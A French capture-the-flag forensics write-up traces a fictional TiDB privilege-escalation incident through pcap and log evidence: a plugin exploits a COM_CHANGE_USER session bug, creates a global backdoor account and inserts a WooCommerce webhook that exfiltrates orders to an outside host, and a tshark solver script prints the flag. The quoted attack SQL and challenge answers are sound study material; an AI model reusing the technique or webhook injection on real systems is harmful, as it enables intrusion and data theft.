# tidb ayayay (forensics, id 85)

Thornwick Sites héberge des sites WordPress/WooCommerce. Chaque site possède une base sur **SiteDB**, un cluster TiDB partagé. Chaque site a un compte dédié (`su_<n>`) qui ne doit avoir de droits que sur son propre schéma (`sdb_<n>`). Les clients sont administrateurs de leur WordPress et peuvent donc installer des plugins, lesquels exécutent du PHP dans le conteneur du site.

Le contrôle horaire de dérive des privilèges (`grant-drift`) a trouvé un principal non provisionné, `wc_cache_sync@%`, avec des privilèges **globaux**. Le SOC a conservé :

- une capture complète de 45 minutes du port SQL de `sitedb-sql-1` (`sitedb-sql-1-span-20261216T1748Z.pcapng`, 464 991 paquets) ;
- `tidb.log` du nœud SQL ;
- les logs d'accès nginx des quatre nœuds d'hébergement ;
- les journaux de provisioning, de vérification des identifiants, de backup ;
- le rapport `grant-drift` et l'inventaire des sites/comptes de service.

Le brief `CASE-HANDOFF.md` demande quatre éléments : le **client responsable** (`customer_id`), le **connection ID TiDB** de la première exécution d'une requête non autorisée par les droits du client (`connection_id`), le **site altéré** (`site_id`) dont la configuration stockée a été modifiée via le principal non autorisé, et la **cause racine**, c'est-à-dire le numéro d'issue TiDB amont du défaut produit (sans CVE), tel qu'indiqué dans les release notes publiques. Le flag attendu a le format :

```text
shellmates{<customer_id>_<connection_id>_<site_id>_<issue_number>}
```

## Un compte global qui n'aurait pas dû exister

Je commence par le signal qui a déclenché l'enquête, le rapport `grant-drift` :

```bash
cat evidence/grant-drift/grant-drift-20261216T1834Z.json
```

Extrait :

```json
{
  "generated_utc": "2026-12-16T18:33:56Z",
  "principals_observed": 61,
  "principals_expected": 60,
  "findings": [
    {
      "principal": "wc_cache_sync@%",
      "issue": "principal not in provisioning inventory or service-account register",
      "plugin": "mysql_native_password",
      "password_last_changed_utc": "2026-12-16 18:06:02",
      "global_privileges": [
        "SUPER", "CREATE_USER", "GRANT", "SELECT", "INSERT", "UPDATE",
        "DELETE", "DROP", "PROCESS", "SHUTDOWN"
      ],
      "severity": "high"
    }
  ]
}
```

Le rapport livre déjà une heure précise : `password_last_changed_utc = 2026-12-16 18:06:02`. L'inventaire `service-accounts.csv` confirme que `wc_cache_sync` n'est pas un compte de service légitime : il n'a rien à faire dans le cluster, et son nom évoque pourtant un cache WordPress anodin.

Je cherche alors sa création dans le journal du nœud SQL :

```bash
grep -n 'wc_cache_sync' evidence/sitedb-sql-1/tidb.log
```

Deux lignes « CRUCIAL OPERATION » sortent, toutes deux sur la même connexion :

```text
[... 18:06:02.605 +00:00] [INFO] [session.go:4322] ["CRUCIAL OPERATION"]
  [conn=2100668] [schemaVersion=876]
  ["secure text"="create user {wc_cache_sync@% password = ***}"] [user=]

[... 18:06:02.618 +00:00] [INFO] [session.go:4322] ["CRUCIAL OPERATION"]
  [conn=2100668] [schemaVersion=876]
  ["secure text"="GRANT ALL PRIVILEGES ON *.* TO 'wc_cache_sync'@'%' WITH GRANT OPTION"]
  [user=]
```

La connexion **2100668** a donc exécuté `CREATE USER` puis `GRANT ALL ... ON *.* WITH GRANT OPTION`. Un détail m'interpelle tout de suite : le champ `[user=]` est **vide**, alors que les opérations légitimes affichent par exemple `[user=svc_siteprov@10.84.22.40]`. À qui appartient cette connexion, et comment a-t-elle pu obtenir ce pouvoir ?

## Retrouver la connexion 2100668 dans la capture

Le trafic MySQL des sites clients circule en clair dans le pcap : on y voit aussi bien les requêtes que les réponses. Un piège d'affichage guette cependant : `capinfos` peut montrer les heures en heure locale (CET, `+01:00`), ce qui donne l'impression d'une heure de décalage avec les logs. Le pcap et tous les logs sont en UTC ; j'utilise donc systématiquement `frame.time_utc` dans `tshark`.

J'extrais les champs MySQL intéressants :

```bash
tshark -r evidence/sitedb-mirror/sitedb-sql-1-span-20261216T1748Z.pcapng \
  -Y 'mysql' \
  -T fields -e frame.number -e frame.time_utc -e tcp.stream \
  -e ip.src -e ip.dst -e mysql.command -e mysql.thread_id \
  -e mysql.user -e mysql.schema -e mysql.query \
  -e mysql.response_code -e mysql.error_code -e mysql.error.message
```

Le message d'accueil du serveur contient le **Thread ID** MySQL, autrement dit le connection ID TiDB (`mysql.thread_id`). C'est lui qui permet de faire le lien entre un `[conn=NNNN]` de `tidb.log` et un flux TCP du pcap. Pour 2100668 :

```bash
tshark -r ... -Y 'mysql.server_greeting' \
  -T fields -e frame.number -e frame.time_utc -e tcp.stream \
  -e ip.src -e ip.dst -e mysql.thread_id | grep 2100668
```

Résultat :

```text
175285  2026-12-16T18:06:02.597097Z  1554  10.84.22.11  3306  10.84.17.43  32787  2100668
```

La connexion 2100668 correspond au flux TCP 1554, qui arrive de `10.84.17.43`. Je remarque au passage que la source n'est pas l'adresse d'un service d'administration (`10.84.22.x`) mais celle d'un conteneur client.

## COM_CHANGE_USER raté, session qui part en vrille

En filtrant les commandes MySQL `COM_CHANGE_USER` (commande 17) vers des comptes inexistants `nx_*`, je trouve exactement quatre tentatives, toutes provenant de `10.84.17.43` :

```bash
tshark -r ... -Y 'mysql.command==17 && mysql.user contains "nx_"' \
  -T fields -e frame.number -e frame.time_utc -e tcp.stream \
  -e ip.src -e mysql.user
```

Sortie :

```text
689   17:55:41.643  nx_c472711c22e32479
1072  18:00:22.165  nx_9fc744be602abd68
1205  18:01:53.372  nx_cba67bd13590e29e
1554  18:06:02.598  nx_f51200a450364e18
```

Ces quatre flux correspondent respectivement aux connexions TiDB `2098938`, `2099704`, `2099970` et `2100668`. En regardant de plus près le flux 1554, celui qui crée `wc_cache_sync` :

```bash
tshark -r ... -Y 'tcp.stream==1554 && (mysql.command || mysql.login_request || mysql.server_greeting || mysql.response_code || mysql.error_code)' \
  -T fields -e frame.number -e frame.time_utc -e ip.src -e mysql.command \
  -e mysql.user -e mysql.schema -e mysql.query \
  -e mysql.response_code -e mysql.error_code -e mysql.error.message
```

J'obtiens la séquence suivante :

```text
175287 18:06:02.597245  login_request  user=su_2598 schema=sdb_2598
175289 18:06:02.598      response 0x00 (OK)
175290 18:06:02.598749  cmd=17 (COM_CHANGE_USER) user=nx_f51200a450364e18 schema=sdb_2598
175291 18:06:02.604498      response 0xff / errno 1045
        Access denied for user 'nx_f51200a450364e18'@'10.84.17.43'
175292 18:06:02.605165  cmd=3  CREATE USER 'wc_cache_sync'@'%' IDENTIFIED BY 'Ch-UUD6w36k6tb6UyrvIB4MF'
175293 18:06:02.617286      response 0x00 (OK)
175294 18:06:02.617852  cmd=3  GRANT ALL PRIVILEGES ON *.* TO 'wc_cache_sync'@'%' WITH GRANT OPTION
175295 18:06:02.630457      response 0x00 (OK)
175296 18:06:02.630922  cmd=3  SELECT User, Host, plugin FROM mysql.user WHERE User = 'wc_cache_sync'
175297 18:06:02.632843      response (rows)
```

La connexion s'était d'abord authentifiée avec les identifiants du site `corvanestudio.test` : `su_2598` sur le schéma `sdb_2598`. Juste après, un `COM_CHANGE_USER` vers un utilisateur inexistant échoue (`Access denied`, errno 1045). Puis, **sur la même connexion**, `CREATE USER` et `GRANT ALL ON *.*` passent sans problème.

Le principal `wc_cache_sync` dispose désormais de tous les privilèges globaux, avec `GRANT OPTION`. Son mot de passe est visible en clair dans la requête (`Ch-UUD6w36k6tb6UyrvIB4MF`, à considérer comme compromis). Presque immédiatement, un nouveau flux (stream 1555, frame 175307) se connecte en tant que `wc_cache_sync` et exécute `SELECT CURRENT_USER()`, ce qui confirme que le compte est opérationnel.

## Pourquoi un échec d'authentification ouvre tous les droits

Dans MySQL, `COM_CHANGE_USER` permet de changer d'utilisateur sur une connexion existante. Dans les versions TiDB affectées, le gestionnaire de connexion modifie l'utilisateur courant et ferme/remplace le contexte de session **avant** d'avoir terminé l'authentification. Lorsque l'authentification du nouvel utilisateur échoue (ici, parce que le compte `nx_*` n'existe pas), TiDB renvoie bien une erreur 1045 au client mais ne restaure pas l'ancien état de session. La connexion reste dans un état incohérent : le contexte utilisateur est vide, ce que traduisent les logs `tidb.log` avec `[user=]`, et les contrôles de privilèges qui suivent sont contournés.

On voit d'ailleurs une trace directe du dysfonctionnement dès le premier essai : après un `COM_CHANGE_USER` refusé, la requête `SELECT CURRENT_USER()` échoue avec `[err=..."Missing session variable when eval builtin"]` (frames 70994/70995, connexion 2098938). Les variables de session de l'utilisateur ne sont tout simplement plus initialisées.

Le correctif amont figure dans les **release notes publiques TiDB 8.5.8** (27 août 2026) :

> Fix the issue that `COM_CHANGE_USER` authentication failure might leave the
> connection in an inconsistent session state **#69691** @ bb7133

La PR corrige le problème en sauvegardant l'ancien utilisateur, l'ancienne base, le plugin d'authentification et l'ancien contexte avant `COM_CHANGE_USER`, puis en les restaurant si une étape d'authentification échoue. Le défaut n'a pas de CVE ; le numéro d'issue listé dans les release notes publiques est **69691**. C'est la quatrième réponse demandée par le brief.

## Quatre tentatives, une première requête hors privilèges

Les quatre flux ne se comportent pas tous de la même façon. Pour chacun, je regarde ce qui précède et ce qui suit le `COM_CHANGE_USER` refusé :

| Flux | Conn ID | Heure UTC | Utilisateur initial | Ce qui se passe |
|---:|---:|---|---|---|
| 689 | 2098938 | 17:55:41 | `su_2598` / `sdb_2598` | `SET GLOBAL max_allowed_packet` → **refusé** 1227 ; `COM_CHANGE_USER nx_c472...` → refusé 1045 ; `SELECT CURRENT_USER()` → erreur 1105. Premier essai, aucune action hors privilèges réussie. |
| 1072 | **2099704** | 18:00:22 | `su_2598` / `sdb_2598` | `SET GLOBAL` → refusé 1227 ; `COM_CHANGE_USER nx_9fc7...` → refusé 1045 ; **`SET GLOBAL max_allowed_packet = 67108864` → OK**. Première exécution réussie d'une requête non permise. |
| 1205 | 2099970 | 18:01:53 | `su_2598` / `sdb_2598` | `CREATE USER IF NOT EXISTS 'su_2598'@'%'` et `GRANT USAGE ON *.*` d'abord refusés (1227 / 8121) ; après `COM_CHANGE_USER nx_cba6...` refusé, les deux mêmes statements **réussissent** (frames 134736-134739). |
| 1554 | 2100668 | 18:06:02 | `su_2598` / `sdb_2598` | `COM_CHANGE_USER nx_f512...` refusé ; **`CREATE USER 'wc_cache_sync'@'%'` + `GRANT ALL PRIVILEGES ON *.* ... WITH GRANT OPTION` → OK**. |

Le flux 1072 est celui qui répond au finding « First exercise of excess privilege » :

```text
118812 18:00:22.161993  login_request user=su_2598 schema=sdb_2598
118814 18:00:22.162598  OK
118815 18:00:22.163023  SELECT @@GLOBAL.max_allowed_packet
118817 18:00:22.164830  SET GLOBAL max_allowed_packet = 67108864
118818 18:00:22.165362  ERR 1227 Access denied; you need SUPER or SYSTEM_VARIABLES_ADMIN
118819 18:00:22.165905  COM_CHANGE_USER user=nx_9fc744be602abd68 schema=sdb_2598
118820 18:00:22.166193  ERR 1045 Access denied for user 'nx_9fc744be602abd68'@'10.84.17.43'
118821 18:00:22.166583  SET GLOBAL max_allowed_packet = 67108864
118822 18:00:22.172867  OK
```

Le journal serveur confirme l'exécution :

```text
[2026/12/16 18:00:22.165 +00:00] [WARN] ... Access denied; you need (at least one of) the SUPER or SYSTEM_VARIABLES_ADMIN privilege(s) ...
[2026/12/16 18:00:22.166 +00:00] [INFO] ... ["Change User"] ... user:nx_9fc744be602abd68 ... err="[server:1045]Access denied ..."
[2026/12/16 18:00:22.172 +00:00] [INFO] [set.go:170] ["set global var"] [conn=2099704] [name=max_allowed_packet] [val=67108864]
```

Le flux 689 (17:55:41) avait tenté la même chose, mais le `SET GLOBAL` était refusé et aucune requête hors privilèges n'avait réussi ensuite. Le premier **exercice effectif** du privilège excédentaire est donc bien la connexion **2099704** (flux 1072), à `18:00:22.172867 UTC`.

Attention à ne pas confondre ce `SET GLOBAL` avec ceux du service légitime `svc_tunables@10.84.22.55`, qui réapplique les variables globales toutes les 10 minutes (par exemple la connexion 2099550 à 17:59:28 ou 2101274 à 18:09:28, toutes deux depuis `10.84.22.55`). La connexion 2099704 vient, elle, de `10.84.17.43`, un conteneur client, et suit un `COM_CHANGE_USER` échoué.

## Qui se cache derrière su_2598 ?

La connexion 2099704 s'authentifie avec `su_2598`. Dans `evidence/inventory/sites.csv` :

```text
st-5c3a4a,C-739904,Corvane Studio,corvanestudio.test,basic,sites-node-06,su_2598,sdb_2598,active,2022-09-14
st-f131e9,C-739904,Corvane Studio,corvanestudioportfolio.test,basic,sites-node-08,su_2469,sdb_2469,active,2024-06-18
```

`su_2598` correspond au site `st-5c3a4a` (`corvanestudio.test`) du client **C-739904** (Corvane Studio). Ce client possède également le second site `st-f131e9` (`corvanestudioportfolio.test`).

Les logs nginx confirment le mapping interne : les requêtes de loopback `/wp-cron.php` émises par `10.84.17.43` portent le Host `corvanestudio.test` (nœud `sites-node-06`), et celles de `10.84.17.90` portent le Host `corvanestudioportfolio.test` (nœud `sites-node-08`) :

```bash
grep -h '^10\.84\.17\.43 ' evidence/web-edge/sites-node-06-nginx-access.log | head -1
# 10.84.17.43 ... "POST /wp-cron.php..." ... "https://corvanestudio.test"
grep -h '^10\.84\.17\.90 ' evidence/web-edge/sites-node-08-nginx-access.log | head -1
# 10.84.17.90 ... "POST /wp-cron.php..." ... "https://corvanestudioportfolio.test"
```

Reste à comprendre comment le code PHP a été introduit. L'adresse externe `198.51.100.73` n'apparaît que sur les deux sites de Corvane Studio. Sur le premier site `corvanestudio.test` :

```text
17:54:13 GET  /wp-login.php                                      200
17:54:23 POST /wp-login.php                                      302  (connexion admin réussie)
17:54:45 POST /wp-admin/update.php?action=upload-plugin          200
17:54:48 GET  /wp-admin/plugins.php?action=activate&plugin=perf-cache-tools%2Fperf-cache-tools.php
17:55:35 GET  /wp-admin/admin.php?page=pct-tools                 200
17:55:41 POST /wp-json/pct/v1/diag                               500  (1re tentative, stream 689)
18:00:15 GET  /wp-admin/admin.php?page=pct-tools                 200
18:00:22 POST /wp-json/pct/v1/diag                               200  (stream 1072)
18:01:45 GET  /wp-admin/admin.php?page=pct-tools                 200
18:01:53 POST /wp-json/pct/v1/diag?scope=account                 200  (stream 1205)
18:05:55 GET  /wp-admin/admin.php?page=pct-tools                 200
18:06:02 POST /wp-json/pct/v1/sync                               200  (stream 1554)
```

Le même utilisateur `198.51.100.73` recommence sur le second site `corvanestudioportfolio.test` à partir de 18:09:13 : connexion admin, upload et activation du même plugin `perf-cache-tools`, puis appels aux endpoints `/wp-json/pct/v1/sync?op=inventory` (18:10:42), `?op=apply` (18:17:09) et `?op=export` (18:24:52).

Le plugin `perf-cache-tools` est donc le code PHP qui, exécuté dans le conteneur du site, se sert des identifiants MySQL du site (`su_2598`) puis du compte global créé (`wc_cache_sync`) pour parler à SiteDB. Le client derrière toute cette activité est **C-739904**, ce qui donne la première réponse.

## Ce que wc_cache_sync a réellement modifié

Je récupère maintenant toutes les connexions authentifiées avec `wc_cache_sync` :

```bash
tshark -r ... -Y 'mysql.login_request && mysql.user=="wc_cache_sync"' \
  -T fields -e frame.number -e frame.time_utc -e tcp.stream -e ip.src
```

Quatre sessions ressortent :

| Flux | Heure | Source | Usage |
|---:|---|---|---|
| 1555 | 18:06:02 | 10.84.17.43 (`corvanestudio.test`) | `SELECT CURRENT_USER()` juste après création |
| 1966 | 18:10:42 | 10.84.17.90 (`corvanestudioportfolio.test`) | inventaire : `information_schema.TABLES` + comptage de commandes sur 12 schémas `sdb_*` |
| 2507 | 18:17:09 | 10.84.17.90 | lecture de `sdb_2456`, puis **écriture** |
| 3145 | 18:24:42 | 10.84.17.90 | lecture/exfiltration des commandes et PII de `sdb_2652` et `sdb_3124` |

Le flux 2507 est le seul à effectuer des écritures. J'extrais ses requêtes :

```bash
tshark -r ... -Y 'tcp.stream==2507 && mysql.query' \
  -T fields -e frame.number -e frame.time_utc -e mysql.query
```

On y trouve notamment :

```sql
-- 293411  18:17:09.808
SELECT option_value FROM sdb_2456.wp_options
WHERE option_name = 'woocommerce_tillpoint_settings';

-- 293413
SELECT u.ID, u.user_login, u.user_email
FROM sdb_2456.wp_users u
INNER JOIN sdb_2456.wp_usermeta m
  ON m.user_id = u.ID AND m.meta_key = 'wp_capabilities'
WHERE m.meta_value LIKE '%administrator%';

-- 293415
SELECT webhook_id, status, name, topic, delivery_url
FROM sdb_2456.wp_wc_webhooks;

-- 293417  18:17:09.816292  (frame suivant = OK)
INSERT INTO sdb_2456.wp_wc_webhooks
  (status, name, user_id, delivery_url, secret, topic,
   date_created, date_created_gmt, date_modified, date_modified_gmt,
   api_version, failure_count, pending_delivery)
VALUES
  ('active', 'Order sync', 1,
   'https://hooks.paynotify-relay.test/v2/n/4427abc384cf65985a9d',
   'HsKp4UzouA8p4KHY7JDSAPUlv6XyPW62',
   'order.created', NOW(), UTC_TIMESTAMP(), NOW(), UTC_TIMESTAMP(),
   3, 0, 0);

-- 293419  18:17:09.820286
DELETE FROM sdb_2456.wp_options
WHERE option_name = '_transient_woocommerce_webhook_ids_status_active';

-- 293421
SELECT webhook_id, status, topic, delivery_url
FROM sdb_2456.wp_wc_webhooks WHERE status = 'active';
```

C'est une modification persistante de la configuration WooCommerce du schéma `sdb_2456` : ajout d'un webhook actif « Order sync » vers `hooks.paynotify-relay.test` pour exfiltrer les commandes (`order.created`), avec un secret partagé, et suppression du transient de cache correspondant pour rendre le webhook immédiatement visible par WooCommerce.

L'inventaire `sites.csv` associe `sdb_2456` à :

```text
st-ac73d0,C-417374,Marrowby Outfitters,marrowbyoutfitters.test,commerce,sites-node-07,su_2456,sdb_2456,active,2022-03-01
```

Le site altéré est donc **`st-ac73d0`** (Marrowby Outfitters, client C-417374). L'action HTTP correspondante est `POST /wp-json/pct/v1/sync?op=apply` sur `corvanestudioportfolio.test` à 18:17:09 (200), ce qui recoupe parfaitement le pcap et `tidb.log`.

Les flux 1966 et 3145 montrent aussi de la reconnaissance et de l'exfiltration en lecture :

- 1966 (18:10:42) : comptage de commandes pour 12 schémas commerce (`sdb_2456`, `sdb_2652`, `sdb_2997`, `sdb_3124`, `sdb_3833`, `sdb_3949`, `sdb_4249`, `sdb_4419`, `sdb_4455`, `sdb_4472`, `sdb_4516`, `sdb_4739`) ;
- 3145 (18:24:42) : lecture des 500 dernières commandes et coordonnées de facturation de `sdb_2652` (site `st-dbf7af`, Whitlow Cartography) et `sdb_3124` (site `st-8d2640`, Hollins Physio), plus les réglages `woocommerce_tillpoint_settings`.

Ces lectures ne changent pas la configuration ; le site dont la configuration stockée a été modifiée reste `st-ac73d0`.

## Les quatre réponses et le flag

En rassemblant les preuves :

| # | Finding | Valeur | Preuve principale |
|---:|---|---|---|
| 1 | Client responsable | **C-739904** | `sites.csv` : `su_2598` -> `st-5c3a4a` `corvanestudio.test` ; logs nginx : `10.84.17.43` -> `corvanestudio.test` ; upload admin de `perf-cache-tools` par `198.51.100.73` |
| 2 | Première exécution hors privilèges | **2099704** | flux 1072 ; frames 118819/118820 `COM_CHANGE_USER` refusé, puis frames 118821/118822 `SET GLOBAL max_allowed_packet = 67108864` accepté ; `tidb.log` 18:00:22.172 `set global var conn=2099704` |
| 3 | Site altéré | **st-ac73d0** | flux 2507 ; frames 293417 (`INSERT INTO sdb_2456.wp_wc_webhooks`) et 293419 (`DELETE FROM sdb_2456.wp_options`) ; `sdb_2456` -> `st-ac73d0` Marrowby Outfitters |
| 4 | Cause racine (issue TiDB) | **69691** | release notes TiDB 8.5.8 : « Fix the issue that `COM_CHANGE_USER` authentication failure might leave the connection in an inconsistent session state #69691 » ; manifesté par les logs `[user=]` et les `COM_CHANGE_USER` refusés suivis de requêtes globales acceptées |

D'où le flag :

```text
shellmates{C-739904_2099704_st-ac73d0_69691}
```

## Le script qui rejoue toute l'analyse

Le script `challenges/forensics/tidb-ayayay/solve.py` automatise cette chaîne avec `tshark` et `csv` : il repère les `COM_CHANGE_USER` suspects vers `nx_*`, isole la première requête privilégiée acceptée, retrouve le client propriétaire de `su_2598`, suit les connexions `wc_cache_sync` jusqu'aux écritures dans `sdb_2456` et affiche le flag. Il prend en argument le répertoire contenant `evidence/` (par défaut `extracted/` s'il existe). Le fichier `challenges/forensics/tidb-ayayay/notes.md` documente en complément la table de correspondance des preuves : flux, connection IDs, frames, logs et schémas.

```python
#!/usr/bin/env python3
"""Solveur « tidb ayayay » (forensics, id 85).

Chaîne d'attribution :
  - logs nginx + inventaire : IP conteneur -> site -> client ;
  - pcap MySQL : connexion cliente (su_2598), COM_CHANGE_USER vers un compte
    inexistant, puis contournement des privilèges TiDB (bug #69691) ;
  - première exécution hors privilèges : SET GLOBAL sur la connexion 2099704 ;
  - création du principal global wc_cache_sync sur la connexion 2100668 ;
  - modification persistante configurée via wc_cache_sync : webhook dans
    sdb_2456 (site st-ac73d0).
"""
import csv
import re
import subprocess
import sys
from pathlib import Path

HERE = Path(__file__).parent
DEFAULT_EVID = Path("/tmp/opencode/agents/agent_f/tidb/tidb-ayayay")
EVID = HERE / "extracted" if (HERE / "extracted").exists() else DEFAULT_EVID
if len(sys.argv) > 1:
    EVID = Path(sys.argv[1])
if not (EVID / "evidence").exists():
    # L'archive s'extrait avec un dossier racine tidb-ayayay/
    alt = EVID / "tidb-ayayay"
    if (alt / "evidence").exists():
        EVID = alt
if not (EVID / "evidence").exists():
    sys.exit(f"Répertoire de preuves introuvable: {EVID}")

PCAP = next((EVID / "evidence/sitedb-mirror").glob("*.pcapng"))
SITES_CSV = EVID / "evidence/inventory/sites.csv"
TSHARK = "tshark"

sites_by_user = {}
sites_by_schema = {}
with open(SITES_CSV, newline="") as f:
    for row in csv.DictReader(f):
        sites_by_user[row["db_user"]] = row
        sites_by_schema[row["db_schema"]] = row


def tshark(display_filter, fields):
    cmd = [
        TSHARK, "-r", str(PCAP), "-Y", display_filter,
        "-T", "fields", "-E", "separator=\t", "-E", "quote=n",
    ]
    for f in fields:
        cmd += ["-e", f]
    out = subprocess.check_output(cmd, text=True, stderr=subprocess.DEVNULL)
    return [l.split("\t") for l in out.splitlines() if l.strip()]


# 1) Tentatives COM_CHANGE_USER vers des comptes inexistants nx_*
mal = tshark('mysql.command==17 && mysql.user contains "nx_"',
             ["frame.number", "frame.time_utc", "tcp.stream", "ip.src", "mysql.user"])
streams = []
for row in mal:
    if len(row) >= 5 and row[4].startswith("nx_"):
        streams.append((int(row[2]), row[1], row[3], row[4]))
print("[*] COM_CHANGE_USER suspects vers comptes nx_* :")
for s, ts, src, user in streams:
    print(f"    stream={s} ts={ts} src={src} user={user}")

# 2) Pour chaque flux suspect : connexion initiale, échec du change-user, puis
#    première requête privilégiée acceptée (réponse OK).
first_excess = None
for stream, ts, src, nxuser in sorted(streams, key=lambda x: x[1]):
    fields = ["frame.number", "frame.time_utc", "mysql.command", "mysql.user",
              "mysql.schema", "mysql.query", "mysql.response_code",
              "mysql.error_code", "mysql.thread_id"]
    rows = tshark(
        f"tcp.stream=={stream} && (mysql.command || mysql.login_request || "
        "mysql.server_greeting || mysql.response_code || mysql.error_code)",
        fields,
    )
    login_user = None
    conn_id = None
    failed_change = False
    pending_kind = None
    pending_query = None
    for r in rows:
        r += [""] * (len(fields) - len(r))
        frame, utc, cmd, user, schema, query, resp, err, thread = r[:9]
        if thread:
            conn_id = int(thread)
        if user and cmd == "" and login_user is None:
            login_user = user
        if cmd == "17":  # COM_CHANGE_USER
            pending_kind = "change"
            pending_query = None
        elif cmd == "3":  # COM_QUERY
            pending_kind = "query"
            pending_query = query
        if resp:
            ok = resp == "0x00"
            if pending_kind == "change":
                failed_change = not ok
                if failed_change:
                    print(f"    [{utc}] conn={conn_id} COM_CHANGE_USER {user} -> refusé ({err})")
            elif pending_kind == "query":
                if failed_change and ok and re.match(
                    r"(?i)^\s*(SET\s+GLOBAL|CREATE\s+USER|GRANT\s+|ALTER\s+USER)", pending_query
                ):
                    print(f"[+] exécution hors privilèges : conn={conn_id} "
                          f"stream={stream} ts={utc} query={pending_query}")
                    if first_excess is None or utc < first_excess["ts"]:
                        first_excess = {
                            "conn": conn_id, "ts": utc, "stream": stream,
                            "login": login_user, "query": pending_query,
                        }
                pending_kind = None
    if first_excess and first_excess["stream"] == stream:
        login_user_out = login_user
        # Chercher le flux de création du principal global wc_cache_sync
print(f"[+] première exécution hors privilèges : conn={first_excess['conn']} "
      f"à {first_excess['ts']} ({first_excess['query']})")
# On récupère l'utilisateur de connexion du flux qui a créé wc_cache_sync
creator = tshark('mysql.query contains "CREATE USER" && mysql.query contains "wc_cache_sync"',
                 ["frame.number", "frame.time_utc", "tcp.stream", "ip.src", "mysql.query"])
create_stream = int(creator[0][2])
create_conn_rows = tshark(f"tcp.stream=={create_stream} && mysql.login_request",
                          ["frame.time_utc", "mysql.user", "mysql.schema"])
create_login = create_conn_rows[0][1] if create_conn_rows else first_excess["login"]
print(f"[+] création du principal global : stream={create_stream} login initial={create_login}")

# 3) Client propriétaire des credentials su_2598
site_resp = sites_by_user[first_excess["login"]]
customer_id = site_resp["customer_id"]
print(f"[+] credentials {first_excess['login']} -> site {site_resp['site_id']} "
      f"({site_resp['domain']}, {site_resp['hosting_node']}) -> client {customer_id}")

# 4) Connexions authentifiées en tant que wc_cache_sync, et écritures SQL
wc_logins = tshark('mysql.login_request && mysql.user=="wc_cache_sync"',
                   ["frame.number", "frame.time_utc", "tcp.stream", "ip.src"])
write_sites = {}
for row in wc_logins:
    stream = int(row[2])
    print(f"[*] wc_cache_sync login stream={stream} ts={row[1]} src={row[3]}")
    qrows = tshark(f"tcp.stream=={stream} && mysql.query",
                   ["frame.number", "frame.time_utc", "mysql.query"])
    for fr, utc, query in qrows:
        if re.match(r"(?i)^\s*(INSERT|UPDATE|DELETE|REPLACE)\b", query):
            m = re.search(r"(?i)\b(sdb_\d+)\b", query)
            if not m:
                continue
            schema = m.group(1)
            s = sites_by_schema[schema]
            print(f"    [+] écriture config: ts={utc} {query[:160]}")
            print(f"        schéma {schema} -> site {s['site_id']} ({s['domain']}, client {s['customer_id']})")
            write_sites[s["site_id"]] = s

assert first_excess and first_excess["conn"] == 2099704, first_excess
assert len(write_sites) == 1, write_sites.keys()
altered_site = next(iter(write_sites))
if altered_site != "st-ac73d0":
    print(f"[!] site modifié inattendu: {altered_site}")

# 5) Défaut produit : release notes TiDB 8.5.8, issue #69691
ISSUE = 69691
print("[+] Cause racine : COM_CHANGE_USER échoué laisse la session TiDB dans un état "
      "incohérent (release notes TiDB 8.5.8, issue #69691).")
flag = f"shellmates{{{customer_id}_{first_excess['conn']}_{altered_site}_{ISSUE}}}"
print("FLAG:", flag)
```

Le flag final est donc :

```text
shellmates{C-739904_2099704_st-ac73d0_69691}
```
